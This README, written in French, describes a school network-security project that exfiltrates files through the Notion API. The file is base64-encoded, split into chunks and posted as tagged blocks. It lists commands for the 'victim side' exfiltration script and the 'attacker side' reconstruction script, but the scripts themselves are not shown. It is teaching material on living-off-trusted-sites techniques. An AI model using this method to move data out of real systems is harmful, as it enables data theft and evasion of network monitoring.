# Exfiltration via Notion

Projet scolaire — Cours de sécurité réseau.

Démonstration d'exfiltration de données en utilisant l'API Notion comme canal de transport, via des blocs de texte encodés en base64.

## Prérequis

- `bash`
- `curl`
- `base64` (coreutils)
- `python3`
- Un compte Notion avec une intégration et une page partagée

## Configuration

Avant toute utilisation, remplacer dans **les deux scripts** :

```
TOKEN="YOUR_NOTION_TOKEN_HERE"   →  ton token d'intégration Notion
PAGE_ID="..."                    →  l'ID de ta page Notion
```

## Usage

### Exfiltrer un fichier (côté victime)

```bash
./exfiltration.sh /chemin/vers/fichier
```

Fonctionne avec n'importe quel type de fichier (.txt, .json, .py, binaires, etc.)

### Reconstruire le fichier (côté attaquant)

```bash
./reconstruct.sh nom_du_fichier
```

Le fichier est reconstruit dans le répertoire courant.

## Flow

```
fichier → base64 → chunks de 1900 chars → blocs Notion
                                                  ↓
                             [EXFIL:001/007:fichier.txt] SGVsbG8K...
                             [EXFIL:002/007:fichier.txt] 3dHJlYW0K...
```

Le script reconstruct récupère les blocs dans l'ordre, reconstitue le base64 et décode le fichier original.

## Contexte pédagogique

Ce projet illustre le concept de "Living Off Trusted Sites" (LOTS) : utiliser des services légitimes et reconnus (ici Notion) comme canal d'exfiltration pour contourner les filtrages réseau classiques.
